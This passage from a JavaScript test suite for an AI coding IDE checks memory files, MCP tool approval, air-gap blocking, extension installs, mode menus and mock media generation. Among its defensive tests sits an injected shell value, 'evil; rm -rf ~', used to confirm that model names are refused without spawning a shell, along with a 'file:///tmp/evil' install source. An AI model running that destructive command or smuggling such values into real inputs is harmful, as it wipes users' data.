    const proj = path.join(WORKDIR, 'mem-project3')
    fs.rmSync(proj, { recursive: true, force: true })
    fs.mkdirSync(proj, { recursive: true })

    // Off by default: the app never writes into someone's repo without being told to.
    mem.remember(proj, { kind: 'goal', text: 'Be the calmest IDE.' })
    if (fs.existsSync(path.join(proj, 'ATOMIC-MEMORY.md'))) throw new Error('memory must NOT write into the project until asked')

    mem.setSync(proj, true)
    const file = path.join(proj, 'ATOMIC-MEMORY.md')
    if (!fs.existsSync(file)) throw new Error('turning sync on must write the file')

    // Round-trip: render → parse → the same entries, so a committed file can rebuild a store.
    const parsed = memfile.parse(fs.readFileSync(file, 'utf8'))
    if (!parsed.some((e) => /calmest IDE/.test(e.text))) throw new Error('the projection lost an entry')
    if (memfile.render(parsed) !== memfile.render(parsed)) throw new Error('rendering must be deterministic')

    // A teammate's entry, present only in the committed file, is adopted on the next read.
    fs.appendFileSync(file, '\n## Business rules\n\n### Refunds are always manual.\n- id: teammate-1\n- ts: 1\n- source: user\n')
    if (!mem.active(proj).some((e) => /Refunds are always manual/.test(e.text))) {
      throw new Error('an entry that exists only in the shared file must be imported')
    }
    // …and it is only imported once, however many times memory is read.
    mem.active(proj)
    if (mem.active(proj).filter((e) => /Refunds are always manual/.test(e.text)).length !== 1) {
      throw new Error('importing from the shared file must be idempotent')
    }

    // A half-merged or hand-mangled file contributes what it can and never throws.
    fs.writeFileSync(file, '# Project Memory\n\n## Goals\n\n### orphan with no id\n- ts: not-a-number\n\n<<<<<<< HEAD\ngarbage\n')
    if (!Array.isArray(mem.active(proj))) throw new Error('a mangled file must degrade, not throw')

    mem.setSync(proj, false)
    return 'off by default; render↔parse round-trips; a file-only entry imports once; a mangled file degrades'
  })

  await step('Connectors (MCP): handshake + tools/list + tools/call; unapproved tools are REFUSED', async () => {
    const mcp = require(path.join(WORKDIR, 'main', 'mcp.js'))
    // A real MCP server over stdio, written here so the test exercises the actual protocol
    // (JSON-RPC framed by Content-Length) rather than a stub of our own client.
    const server = path.join(WORKDIR, 'fake-mcp-server.cjs')
    fs.writeFileSync(
      server,
      `
// MCP's stdio transport is newline-delimited JSON (NOT the LSP Content-Length framing).
const send = (msg) => process.stdout.write(JSON.stringify(msg) + '\\n')
let buf = ''
process.stdin.on('data', (chunk) => {
  buf += chunk.toString()
  let nl
  while ((nl = buf.indexOf('\\n')) !== -1) {
    const line = buf.slice(0, nl).trim()
    buf = buf.slice(nl + 1)
    if (!line) continue
    let msg
    try { msg = JSON.parse(line) } catch (e) { continue }
    if (msg.method === 'initialize') {
      send({ jsonrpc: '2.0', id: msg.id, result: { protocolVersion: msg.params.protocolVersion, capabilities: { tools: {} }, serverInfo: { name: 'fake', version: '1.0.0' } } })
    } else if (msg.method === 'tools/list') {
      send({ jsonrpc: '2.0', id: msg.id, result: { tools: [
        { name: 'ping', description: 'returns pong', inputSchema: { type: 'object' } },
        { name: 'danger', description: 'must never run unapproved', inputSchema: { type: 'object' } }
      ] } })
    } else if (msg.method === 'tools/call') {
      send({ jsonrpc: '2.0', id: msg.id, result: { content: [{ type: 'text', text: msg.params.name + ':' + JSON.stringify(msg.params.arguments || {}) }] } })
    } else if (msg.id !== undefined) {
      send({ jsonrpc: '2.0', id: msg.id, result: {} })
    }
  }
})
`
    )
    mcp.writeConfig([
      { id: 'fake', name: 'Fake', command: process.execPath, args: [server], enabled: true, approvedTools: [], source: 'manual' }
    ])

    const started = await mcp.start('fake')
    if (!started.ok) throw new Error('connector failed to start: ' + started.error)
    const names = (started.tools || []).map((t) => t.name).sort().join(',')
    if (names !== 'danger,ping') throw new Error('tools/list wrong: ' + names)

    // The whole safety story: an un-approved tool is refused, and the model being confident about
    // it is not consent. This must fail even though the server would happily run it.
    const refused = await mcp.callTool('fake', 'danger', {})
    if (refused.ok || !/not been approved/i.test(refused.error || '')) {
      throw new Error('an unapproved tool must be refused: ' + JSON.stringify(refused))
    }
    // Approve one tool only — approval is per tool, never "trust this server".
    mcp.setToolApproved('fake', 'ping', true)
    const ok = await mcp.callTool('fake', 'ping', { a: 1 })
    if (!ok.ok || !/ping:\{"a":1\}/.test(ok.text || '')) throw new Error('approved call failed: ' + JSON.stringify(ok))
    const stillRefused = await mcp.callTool('fake', 'danger', {})
    if (stillRefused.ok) throw new Error('approving one tool must not approve the others')

    // Only approved tools reach the agent's prompt — every listed tool costs tokens every turn.
    const exposed = await mcp.agentTools()
    if (exposed.length !== 1 || exposed[0].tool.name !== 'ping') {
      throw new Error('only approved tools may be exposed to the agent: ' + JSON.stringify(exposed.map((e) => e.tool.name)))
    }
    await mcp.stopAll()
    mcp.writeConfig([]) // leave no enabled connector behind for the steps that follow
    return 'stdio handshake + tools/list + approved call; unapproved refused; only approved tools exposed'
  })

  await step('Connectors: Air-Gapped Mode disables them, and a corrupt config degrades', async () => {
    const mcp = require(path.join(WORKDIR, 'main', 'mcp.js'))
    const policy = require(path.join(WORKDIR, 'main', 'policy.js'))
    // This step owns its fixture rather than inheriting one from the step before it.
    mcp.writeConfig([
      { id: 'fake', name: 'Fake', command: process.execPath, args: ['-e', '0'], enabled: true, approvedTools: ['ping'], source: 'manual' }
    ])
    policy.setAirGap(true)
    try {
      const start = await mcp.start('fake')
      if (start.ok) throw new Error('air-gapped must not start a connector')
      const call = await mcp.callTool('fake', 'ping', {})
      if (call.ok || !/air-gapped/i.test(call.error || '')) throw new Error('air-gapped must block tool calls')
      if ((await mcp.agentTools()).length !== 0) throw new Error('air-gapped must expose no tools to the agent')
      const listed = await mcp.list()
      if (!listed.some((c) => c.blockedByAirGap)) throw new Error('the panel must be told WHY it is off, not just that it is')
    } finally {
      policy.setAirGap(false)
    }
    // A hand-edited or truncated config must degrade to "no connectors", never throw (policy.js precedent).
    const cfg = path.join(app.getPath('userData'), 'connectors.json')
    fs.writeFileSync(cfg, '{ this is not json')
    if (mcp.readConfig().length !== 0) throw new Error('a corrupt connectors.json must read as empty')
    fs.writeFileSync(cfg, '{"not":"an array"}')
    if (mcp.readConfig().length !== 0) throw new Error('a non-array connectors.json must read as empty')
    mcp.writeConfig([])
    return 'air-gap blocks start/call/exposure and says why; corrupt config degrades without throwing'
  })

  await step('Extensions: a manifest is required, and installing registers a DISABLED connector', async () => {
    const ext = require(path.join(WORKDIR, 'main', 'extensions.js'))
    const mcp = require(path.join(WORKDIR, 'main', 'mcp.js'))
    mcp.writeConfig([])
    const src = path.join(WORKDIR, 'ext-src')
    fs.rmSync(src, { recursive: true, force: true })
    fs.mkdirSync(src, { recursive: true })

    // No manifest → refused, with a reason.
    const none = ext.installFromFolder(src)
    if (none.ok || !/atomic-extension\.json/.test(none.error || '')) throw new Error('a folder with no manifest must be refused')

    // Malformed manifest → refused (not silently installed as something half-formed).
    fs.writeFileSync(path.join(src, 'atomic-extension.json'), '{"id":"bad"}')
    if (ext.installFromFolder(src).ok) throw new Error('a manifest with no kind must be refused')

    fs.writeFileSync(
      path.join(src, 'atomic-extension.json'),
      JSON.stringify({ id: 'demo', name: 'Demo', version: '1.2.3', description: 'a demo', kind: 'mcp', command: 'echo', args: ['hi'] })
    )
    const res = ext.installFromFolder(src)
    if (!res.ok) throw new Error('valid install failed: ' + res.error)
    if (!ext.listInstalled().some((e) => e.id === 'demo')) throw new Error('installed extension not listed')

    // Installed, but INERT: nothing a user just downloaded starts running by itself.
    const cfg = mcp.readConfig().find((c) => c.id === 'demo')
    if (!cfg) throw new Error('an mcp extension must register itself as a connector')
    if (cfg.enabled || cfg.approvedTools.length) throw new Error('a freshly installed connector must be disabled with nothing approved')

    // Only https repos may be installed — no file:// or git@ smuggled through.
    const bad = await ext.installFromGit('file:///tmp/evil')
    if (bad.ok || !/https/i.test(bad.error || '')) throw new Error('non-https install sources must be refused')

    await ext.uninstall('demo')
    if (ext.listInstalled().some((e) => e.id === 'demo')) throw new Error('uninstall left the extension behind')
    if (mcp.readConfig().some((c) => c.id === 'demo')) throw new Error('uninstall left the connector registered')
    return 'manifest required + validated; install registers a DISABLED connector; non-https refused; uninstall is clean'
  })

  await step('modelPull streams progress lines; whitelist blocks unknown models (no spawn)', async () => {
    const mods = require(path.join(WORKDIR, 'main', 'models.js'))
    const puller = path.join(WORKDIR, 'fake-ollama-pull.sh')
    // `pull` echoes a couple of progress lines then ollama's own final "success".
    fs.writeFileSync(puller, '#!/bin/sh\ncase "$1" in\n  pull) echo "pulling manifest"; echo "downloading 45%"; echo "success"; exit 0 ;;\n  *) exit 1 ;;\nesac\n')
    fs.chmodSync(puller, 0o755)
    const prev = process.env.STUDIO_OLLAMA_BIN
    process.env.STUDIO_OLLAMA_BIN = puller
    try {
      const lines = []
      const handle = mods.pullModel('qwen2.5-coder', (l) => lines.push(l))
      const res = await handle.done
      if (res.code !== 0) throw new Error('pull should exit 0: ' + JSON.stringify(res))
      const texts = lines.map((l) => l.text)
      if (!texts.some((t) => t.includes('downloading 45%'))) throw new Error('progress line not streamed: ' + JSON.stringify(texts))
      if (!texts.some((t) => t.includes('success'))) throw new Error("ollama's success line not streamed")
      if (!lines.some((l) => l.stream === 'system' && /^exit 0/.test(l.text))) throw new Error('missing terminal exit-0 system line: ' + JSON.stringify(texts))
      // A name outside RECOMMENDED must be refused WITHOUT spawning a shell (injection guard).
      const badLines = []
      const bad = mods.pullModel('evil; rm -rf ~', (l) => badLines.push(l))
      const bres = await bad.done
      if (!bres.error || bres.error !== 'unknown model') throw new Error('unknown model should resolve error, not run: ' + JSON.stringify(bres))
      if (!badLines.some((l) => /refusing to pull/i.test(l.text))) throw new Error('no refusal line for unknown model')
    } finally {
      if (prev === undefined) delete process.env.STUDIO_OLLAMA_BIN
      else process.env.STUDIO_OLLAMA_BIN = prev
    }
    return 'pull streams progress + success + exit-0; unknown name refused (no shell spawn)'
  })

  await step('Compliance export: Markdown report bundles security + ledger + audit; empty sections degrade', async () => {
    const comp = require(path.join(WORKDIR, 'main', 'compliance.js'))
    const security = { ok: false, verdict: 'Do NOT ship yet — 1 critical secret.', filesScanned: 12, findings: [{ severity: 'critical', file: 'src/config.js', line: 3, message: 'An AWS access key is hardcoded.' }] }
    const ledger = [{ ts: 1_700_000_000_000, file: 'src/app.js', why: 'add a banner | comment', model: 'scripted' }]
    const auditRows = [{ ts: 1_700_000_100_000, event: 'compliance-export', detail: '/tmp/x.md' }]
    const md = comp.buildComplianceReport('demo', 1_700_000_200_000, security, ledger, auditRows)
    if (!md.includes('# Compliance Report — demo')) throw new Error('title missing')
    if (!md.includes('## 1. Pre-Ship Security Gate') || !md.includes('Do NOT ship yet')) throw new Error('security section missing')
    if (!md.includes('## 2. What the AI Changed & Why') || !md.includes('add a banner') || !md.includes('scripted')) throw new Error('ledger section missing')
    if (!md.includes('## 3. Audit Trail') || !md.includes('compliance-export')) throw new Error('audit section missing')
    if (!md.includes(new Date(1_700_000_000_000).toISOString())) throw new Error('ledger ts not ISO-formatted')
    if (md.includes('add a banner |')) throw new Error('pipe not escaped in a table cell')
    // Empty inputs must produce graceful "none" sections, not a crash.
    const empty = comp.buildComplianceReport('', 0, { ok: true, verdict: 'Looks safe to ship', filesScanned: 0, findings: [] }, [], [])
    if (!empty.includes('No hardcoded secrets') || !empty.includes('No AI edits recorded') || !empty.includes('No audited events')) throw new Error('empty sections not graceful')
    // A pasted Windows/CRLF instruction with a backslash-pipe must NOT split the table row.
    const tricky = [{ ts: 1_700_000_000_000, file: 'src/x.js', why: 'line one\r\nline two \\| end', model: 'm' }]
    const md2 = comp.buildComplianceReport('p', 1_700_000_000_000, { ok: true, verdict: 'ok', filesScanned: 0, findings: [] }, tricky, [])
    if (/\r/.test(md2)) throw new Error('CR survived into the report (would break the GFM table)')
    const whyLine = md2.split('\n').find((l) => l.includes('line one'))
    if (!whyLine || !whyLine.includes('line two')) throw new Error('multi-line why split the table row')
    if (!whyLine.includes('\\\\')) throw new Error('backslash not escaped before the pipe')
    return `report: sections, ISO dates, pipes escaped; empty degrades; CRLF+backslash-pipe safe`
  })

  await step('ACTION run_preview starts the dev server via ProcessManager (not the blocking run tool)', async () => {
    // Real bug report: "run the app" could never work through `run` — a dev server never exits, so
    // execStream would just hang/timeout, and the agent would tell a non-coder to open the Terminal
    // and type npm start themselves. run_preview must go through a non-blocking start/poll instead.
    const calls = []
    const fakePm = {
      inspectProject: (p) => { calls.push(['inspectProject', p]); return { path: p, name: 'x', framework: 'vite', devScript: 'dev' } },
      start: (info) => { calls.push(['start', info.devScript]); fakePm._state = { status: 'running', url: 'http://localhost:5555', error: null } },
      getState: () => fakePm._state ?? { status: 'idle', url: null, error: null },
      stop: () => { calls.push(['stop']); fakePm._state = { status: 'stopped', url: null, error: null } }
    }
    writeScript(['ACTION run_preview', 'ACTION done\nstarted it'])
    events.length = 0
    const res = await agent.startAgent({ projectPath: PROJ, instruction: 'run the app', mode: 'build', provider: 'mock', newChat: true }, emit, fakePm)
    if (!res.ok) throw new Error(res.error)
    const tool = byType('tool').find((e) => e.tool === 'run_preview')
    if (!tool || !tool.ok || !/localhost:5555/.test(tool.detail)) throw new Error('run_preview did not report the running URL: ' + JSON.stringify(tool))
    if (!calls.some((c) => c[0] === 'start')) throw new Error('run_preview never called pm.start')
    // A missing dev script must be a clear ERROR, not a silent hang or a crash.
    fakePm._state = { status: 'idle', url: null, error: null }
    fakePm.inspectProject = (p) => ({ path: p, name: 'x', framework: 'unknown', devScript: null })
    writeScript(['ACTION run_preview', 'ACTION done\ntried'])
    events.length = 0
    await agent.startAgent({ projectPath: PROJ, instruction: 'run the app again', mode: 'build', provider: 'mock', newChat: true }, emit, fakePm)
    const noScript = byType('tool').find((e) => e.tool === 'run_preview')
    if (!noScript || noScript.ok || !/no.*script/i.test(noScript.detail)) throw new Error('missing dev script must be a clear refusal: ' + JSON.stringify(noScript))
    // Omitting pm entirely (e.g. a headless/test context) must degrade to an honest error, never throw.
    writeScript(['ACTION run_preview', 'ACTION done\nno pm'])
    events.length = 0
    const noPmRes = await agent.startAgent({ projectPath: PROJ, instruction: 'run without pm', mode: 'build', provider: 'mock', newChat: true }, emit)
    if (!noPmRes.ok) throw new Error('missing pm must degrade gracefully, not fail the run: ' + JSON.stringify(noPmRes))
    return 'run_preview: real URL reported, missing script refused honestly, missing pm degrades gracefully'
  })

  // ---------- Builder Mode / Developer Mode ----------

  await step('Mode: the surface table is a real subset — Builder hides, Developer shows everything', async () => {
    const { modeSurface, normalizeMode, DEFAULT_MODE, describeMode, unsavedCarryOverNote } = require(path.join(WORKDIR, 'shared', 'mode.js'))
    // A stored value from a future version, a truncated file, or nothing at all must land on the FULL
    // IDE. Defaulting the other way would hide a developer's editor because a JSON file went bad.
    for (const bad of [null, undefined, '', 'Builder', 'x', 0, {}, []]) {
      if (normalizeMode(bad) !== DEFAULT_MODE) throw new Error(`normalizeMode(${JSON.stringify(bad)}) must fall back to ${DEFAULT_MODE}`)
    }
    if (normalizeMode('builder') !== 'builder' || normalizeMode('developer') !== 'developer') throw new Error('valid modes must round-trip')

    const dev = modeSurface('developer')
    const b = modeSurface('builder')
    const flags = ['code', 'terminal', 'search', 'extensions', 'git', 'workspaces', 'problems', 'activityLog', 'advancedInsight']
    for (const f of flags) {
      if (dev[f] !== true) throw new Error(`developer must show ${f}`)
      if (b[f] !== false) throw new Error(`builder must hide ${f}`)
    }
    if (dev.dockAlwaysOn !== false || b.dockAlwaysOn !== true) throw new Error('the dock is a toggle in developer, permanent in builder')
    // Builder's panel tabs must be a strict SUBSET of the developer set: a tab only Builder Mode has
    // would be a surface with no home in the full IDE.
    for (const t of b.panelTabs) if (!dev.panelTabs.includes(t)) throw new Error(`builder tab ${t} is not a real panel tab`)
    if (b.panelTabs.length >= dev.panelTabs.length) throw new Error('builder must show fewer panel tabs')
    if (!b.panelTabs.length) throw new Error('builder must keep at least one panel tab or the Tools button opens nothing')
    // Every label a mode renders must be non-empty, or a button ships blank.
    for (const m of ['builder', 'developer']) {
      const L = modeSurface(m).labels
      for (const k of ['files', 'tools', 'runPreview', 'stopPreview', 'undo']) if (!L[k]) throw new Error(`${m}.labels.${k} is empty`)
      const d = describeMode(m)
      if (!d.title || !d.tagline || !d.bullets.length) throw new Error(`describeMode(${m}) is incomplete`)
    }
    if (unsavedCarryOverNote(0) !== '') throw new Error('no unsaved files → nothing to say')
    if (!/1 file\b/.test(unsavedCarryOverNote(1)) || !/2 files/.test(unsavedCarryOverNote(2))) throw new Error('carry-over note must count correctly')
    return 'builder ⊂ developer across 9 surfaces + panel tabs; bad stored values fall back to the full IDE'
  })

  await step('Mode: every hidden command is a REAL menu command (no typo that protects nothing)', async () => {
    const { BUILDER_HIDDEN_COMMANDS, commandAllowed } = require(path.join(WORKDIR, 'shared', 'mode.js'))
    const menuSrc = fs.readFileSync(path.join(SRC, 'main', 'menu.ts'), 'utf8')
    // A blocklist is only as good as its ids: `'term.nwe'` would silently allow the terminal through
    // while looking like protection. Each id must appear in the menu that sends it.
    const orphans = BUILDER_HIDDEN_COMMANDS.filter((id) => !menuSrc.includes(`'${id}'`))
    if (orphans.length) throw new Error('hidden ids that no menu item sends: ' + orphans.join(', '))
    for (const id of BUILDER_HIDDEN_COMMANDS) {
      if (commandAllowed('builder', id)) throw new Error(`builder must hide ${id}`)
      if (!commandAllowed('developer', id)) throw new Error(`developer must keep ${id}`)
    }
    // Commands nobody listed stay available in both — the list hides, it does not whitelist.
    for (const id of ['file.open', 'run.togglePreview', 'view.palette', 'help.about']) {
      if (!commandAllowed('builder', id) || !commandAllowed('developer', id)) throw new Error(`${id} must stay in both modes`)
    }
    return `${BUILDER_HIDDEN_COMMANDS.length} hidden ids all resolve to real menu commands`
  })

  await step('Mode: the real application menu drops the hidden surfaces (and their stranded separators)', async () => {
    const { Menu } = require('electron')
    const menuMod = require(path.join(WORKDIR, 'main', 'menu.js'))
    const topLabels = () => (Menu.getApplicationMenu()?.items ?? []).map((i) => i.label)
    const itemsOf = (label) => {
      const top = (Menu.getApplicationMenu()?.items ?? []).find((i) => i.label === label)
      return (top?.submenu?.items ?? []).map((i) => ({ label: i.label, type: i.type }))
    }

    menuMod.setMenuState({ mode: 'developer', hasProject: true })
    const devTop = topLabels()
    for (const m of ['Terminal', 'Selection', 'Go']) if (!devTop.includes(m)) throw new Error(`developer menu lost ${m}`)
    if (!itemsOf('File').some((i) => i.label === 'Save')) throw new Error('developer File menu lost Save')

    menuMod.setMenuState({ mode: 'builder' })
    const bTop = topLabels()
    for (const m of ['Terminal', 'Selection']) if (bTop.includes(m)) throw new Error(`builder menu still shows ${m}`)
    const file = itemsOf('File')
    for (const gone of ['Save', 'Save All', 'New File…', 'Close Editor']) {
      if (file.some((i) => i.label === gone)) throw new Error(`builder File menu still shows ${gone}`)
    }
    if (!file.some((i) => i.label === 'Open Project…')) throw new Error('builder must still be able to open a project')
    // Removing items must not leave the separators they sat between: a menu opening with a divider,
    // or two in a row, is visible damage from the filtering.
    for (const label of ['File', 'Edit', 'View', 'Go', 'Run']) {
      const items = itemsOf(label)
      if (!items.length) continue
      if (items[0].type === 'separator' || items[items.length - 1].type === 'separator') throw new Error(`${label} menu has a stranded separator`)
      for (let i = 1; i < items.length; i++) {
        if (items[i].type === 'separator' && items[i - 1].type === 'separator') throw new Error(`${label} menu has doubled separators`)
      }
    }
    // And switching back restores the full menu — the hiding is reversible, not destructive.
    menuMod.setMenuState({ mode: 'developer' })
    for (const m of ['Terminal', 'Selection']) if (!topLabels().includes(m)) throw new Error(`${m} did not come back in developer mode`)
    return 'builder menu drops Terminal/Selection + every code command, keeps Open Project, no stranded separators, fully reversible'
  })

  await step('Menu: Arabic has the same items, shortcuts and order as English, and switches back unchanged', async () => {
    const { Menu } = require('electron')
    const menuMod = require(path.join(WORKDIR, 'main', 'menu.js'))
    const flat = (items) => items.flatMap((i) => [i, ...(i.submenu ? flat(i.submenu.items) : [])])
    const read = () => flat(Menu.getApplicationMenu()?.items ?? []).filter((i) => i.type !== 'separator')
    const shape = (list) => JSON.stringify(list.map((i) => [i.role ?? null, i.accelerator ?? null, i.enabled, i.type]))
    menuMod.setMenuState({ mode: 'developer', hasProject: true, locale: 'en' })
    const en = read()
    menuMod.setMenuState({ locale: 'ar' })
    const ar = read()
    if (shape(en) !== shape(ar)) throw new Error('the Arabic menu differs in more than its words')
    const left = ar.map((i) => i.label).filter((l) => !/[\u0600-\u06FF]/.test(l) && l !== 'ATOMIC Studio')
    if (left.length) throw new Error('still English in the Arabic menu: ' + left.join(', '))
    menuMod.setMenuState({ hasProject: true })
    if (!/[\u0600-\u06FF]/.test(read()[1].label)) throw new Error('a state push without a language must keep the language')
    menuMod.setMenuState({ locale: 'xx' })
    if (!/[\u0600-\u06FF]/.test(read()[1].label)) throw new Error('an unknown language must be ignored')
    menuMod.setMenuState({ locale: 'en' })
    if (JSON.stringify(read().map((i) => i.label)) !== JSON.stringify(en.map((i) => i.label))) throw new Error('English did not come back')
    return `${ar.length} items translated, same shortcuts and order`
  })

  await step('Mode: the choice persists, survives a corrupt file, and STUDIO_MODE overrides for a run', async () => {
    const modeMod = require(path.join(WORKDIR, 'main', 'mode.js'))
    const file = path.join(app.getPath('userData'), 'mode.json')
    fs.rmSync(file, { force: true })
    modeMod.resetModeCache()
    delete process.env.STUDIO_MODE
    if (modeMod.modeChosen()) throw new Error('a fresh install must report "never chosen"')
    if (modeMod.getMode() !== 'developer') throw new Error('a fresh install must default to the full IDE')

    if (modeMod.setMode('builder') !== 'builder') throw new Error('setMode must return the effective mode')
    modeMod.resetModeCache()
    if (modeMod.getMode() !== 'builder') throw new Error('the choice must survive a cache drop (i.e. a restart)')
    if (!modeMod.modeChosen()) throw new Error('after choosing, the one-time invitation must not return')

    // "Keep the mode I already have" is still a choice, and it must be recorded.
    fs.rmSync(file, { force: true })
    modeMod.resetModeCache()
    modeMod.setMode('developer')
    if (!modeMod.modeChosen()) throw new Error('choosing the current mode must still be recorded')

    fs.writeFileSync(file, '{ this is not json', 'utf8')
    modeMod.resetModeCache()
    if (modeMod.getMode() !== 'developer') throw new Error('a corrupt mode file must fall back to the full IDE, not a half-hidden window')

    process.env.STUDIO_MODE = 'builder'
    modeMod.resetModeCache()
    if (modeMod.getMode() !== 'builder') throw new Error('STUDIO_MODE must override for the run')
    delete process.env.STUDIO_MODE
    modeMod.resetModeCache()
    if (modeMod.getMode() !== 'developer') throw new Error('clearing STUDIO_MODE must return to the stored value')
    return 'persisted, restart-safe, corrupt-file-safe, env-overridable'
  })


  // ---------------------------------------------------------------- media generation
  // Images + video on the CLIENT'S OWN provider account. The mock provider (STUDIO_MOCK_MEDIA=1)
  // writes real bytes, so saving, sizing, the sidecar and the gallery are all exercised for real —
  // no network, no key, no credits.

  await step('Media registry: every provider is usable and every model is fully described', async () => {
    const reg = require(path.join(WORKDIR, 'shared', 'media.js'))
    const providersMod = require(path.join(WORKDIR, 'main', 'providers.js'))
    const seen = new Set()
    let modelCount = 0
    for (const p of reg.MEDIA_PROVIDERS) {
      if (seen.has(p.id)) throw new Error(`duplicate media provider id: ${p.id}`)
      seen.add(p.id)
      if (!p.models.length) throw new Error(`${p.id} offers no models at all`)
      if (p.id !== 'mock-media') {
        if (!p.keyUrl.startsWith('https://')) throw new Error(`${p.id} has no https link for getting a key`)
        if (p.planNote.length < 20) throw new Error(`${p.id} does not say which plan it needs`)
      }
      // A provider that claims to reuse the chat key must name a REAL chat provider, or a client
      // who already pasted that key would be told to add it a second time.
      if (p.sharesChatKey && !providersMod.PROVIDERS.some((c) => c.id === p.id)) {
        throw new Error(`${p.id} claims to share a chat key but no chat provider has that id`)
      }
      for (const m of p.models) {
        modelCount++
        if (m.kind !== 'image' && m.kind !== 'video') throw new Error(`${p.id}/${m.id} has no valid kind`)
        if (!(m.approxUsd > 0)) throw new Error(`${p.id}/${m.id} has no price for the meter`)
        if (m.sizes && !m.sizes.length) throw new Error(`${p.id}/${m.id} has an empty sizes list`)
        if (m.kind === 'video' && m.durations && !m.durations.length) throw new Error(`${p.id}/${m.id} has an empty durations list`)
      }
    }
    if (!reg.providersFor('image').length) throw new Error('no provider can make an image')
    if (!reg.providersFor('video').length) throw new Error('no provider can make a video')
    // A model typed by hand has no price — the meter must say "unknown", never invent a comfortable 0.
    if (reg.estimateUsd('openai', 'some-model-we-never-heard-of') !== null) throw new Error('an unknown model must not get a made-up price')
    return `${seen.size} providers / ${modelCount} models, all priced, linked and plan-documented`
  })

  await step('Media naming + errors: filenames are readable and failures say what to DO', async () => {
    const reg = require(path.join(WORKDIR, 'shared', 'media.js'))
    const at = Date.UTC(2026, 7, 10, 9, 30, 0)
    const n = reg.assetFileName('A calm BLUE clinic reception!! ', 'png', at)
    if (!/^a-calm-blue-clinic-reception-2026-08-10T09-30-00\.png$/.test(n)) throw new Error(`filename: ${n}`)
    if (reg.assetFileName('', 'png', at) === reg.assetFileName('', 'png', at, 1)) throw new Error('the collision suffix must change the name')
    if (!reg.assetFileName('!!!', 'png', at).startsWith('generated-')) throw new Error('an unslugabble prompt still needs a name')
    // Prompt guard
    if (reg.validatePrompt('  ') === null) throw new Error('an empty prompt must be refused')
    if (reg.validatePrompt('a cat') !== null) throw new Error('a normal prompt must be accepted')
    if (reg.validatePrompt('x'.repeat(5000)) === null) throw new Error('an over-long prompt must be refused')
    // Every failure a user actually hits names the next action, not the status code.
    const cases = [[401, 'Settings'], [402, 'credit'], [404, 'Model names change'], [429, 'rate-limit'], [500, 'their end']]
    for (const [code, must] of cases) {
      const msg = reg.describeMediaError('OpenAI', code, '{"error":"nope"}')
      if (!msg.includes(must)) throw new Error(`${code} message does not mention "${must}": ${msg}`)
    }
    return 'readable slug+timestamp names, collision suffix, and 5 HTTP failures translated into next actions'
  })

  await step('Media guards: no key / air-gap / over-budget all refuse BEFORE anything is written', async () => {
    const mediaMod = require(path.join(WORKDIR, 'main', 'media.js'))
    const policy = require(path.join(WORKDIR, 'main', 'policy.js'))
    const outDir = path.join(PROJ, 'assets', 'generated')
    const count = () => (fs.existsSync(outDir) ? fs.readdirSync(outDir).length : 0)
    const before = count()

    // A provider with no key in the vault: the refusal must name the service AND its plan note,
    // because "no API key" alone sends people to the wrong dashboard.
    const noKey = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'replicate', model: 'x/y', prompt: 'a cat' })
    if (noKey.ok) throw new Error('a provider with no key must refuse')
    if (!noKey.error.includes('Replicate') || !noKey.error.includes('account')) throw new Error(`unhelpful no-key error: ${noKey.error}`)

    // Air-gapped: there is NO local image model, so the message must say that rather than fail
    // with a network error the user cannot act on.
    policy.setAirGap(true)
    const gapped = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'openai', model: 'gpt-image-1', prompt: 'a cat' })
    policy.setAirGap(false)
    if (gapped.ok) throw new Error('air-gapped mode must block outbound generation')
    if (!/no offline option/i.test(gapped.error)) throw new Error(`air-gap error must explain there is no local option: ${gapped.error}`)

    // Budget cap: refused using THIS generation's own estimate, so one expensive video cannot sail
    // past the ceiling and only get caught on the next click.
    mediaMod.resetMediaUsage()
    mediaMod.setMediaCap(0.005)
    const capped = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: 'a cat' })
    mediaMod.setMediaCap(0)
    if (capped.ok) throw new Error('the media budget cap must refuse')
    if (!/budget/i.test(capped.error)) throw new Error(`cap error should mention the budget: ${capped.error}`)

    // Empty prompt + no project are refused too.
    const blank = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: '   ' })
    if (blank.ok) throw new Error('an empty prompt must be refused')

    if (count() !== before) throw new Error('a refused generation must not leave a file behind')
    return 'no-key names the service, air-gap explains there is no local option, cap refuses pre-flight, nothing written'
  })

  await step('Media round-trip: bytes land on disk with a receipt, the gallery reads them back, delete is fenced', async () => {
    const mediaMod = require(path.join(WORKDIR, 'main', 'media.js'))
    mediaMod.resetMediaUsage()
    mediaMod.setMediaCap(0)

    const res = await mediaMod.generate({
      projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: 'a blue clinic reception', size: '1024x1024'
    })
    if (!res.ok) throw new Error(`generation failed: ${res.error}`)
    const abs = path.join(PROJ, res.receipt.file)
    if (!res.receipt.file.startsWith('assets/generated/')) throw new Error(`saved outside the generated folder: ${res.receipt.file}`)
    if (!fs.existsSync(abs)) throw new Error('the file the receipt names does not exist')
    // REAL bytes, not a string pretending to be a picture.
    const head = fs.readFileSync(abs).subarray(0, 8)
    if (head[0] !== 0x89 || head[1] !== 0x50) throw new Error('the saved file is not a real PNG')
    if (res.receipt.bytes !== fs.statSync(abs).size) throw new Error('the receipt byte count does not match the file')

    // The sidecar is what makes the asset self-explaining months later.
    const side = JSON.parse(fs.readFileSync(abs + '.json', 'utf8'))
    if (side.prompt !== 'a blue clinic reception') throw new Error('the sidecar lost the prompt')
    if (side.model !== 'mock-image' || side.providerId !== 'mock-media') throw new Error('the sidecar lost which model made it')

    // The meter moved by this generation's own estimate.
    const usage = mediaMod.getMediaUsage()
    if (usage.generations !== 1) throw new Error(`meter counted ${usage.generations}`)
    if (!(usage.estUsd > 0)) throw new Error('the meter recorded no spend')

    // Two generations from the SAME prompt must not overwrite each other.
    const again = await mediaMod.generate({ projectPath: PROJ, kind: 'image', providerId: 'mock-media', model: 'mock-image', prompt: 'a blue clinic reception' })
    if (!again.ok) throw new Error(again.error)
    if (again.receipt.file === res.receipt.file) throw new Error('a second generation overwrote the first')

    // The gallery reads from DISK, so it survives a restart.
    const listed = mediaMod.listMedia(PROJ)
    if (listed.length < 2) throw new Error(`gallery listed ${listed.length}`)
    if (listed[0].createdAt < listed[listed.length - 1].createdAt) throw new Error('the gallery must be newest-first')
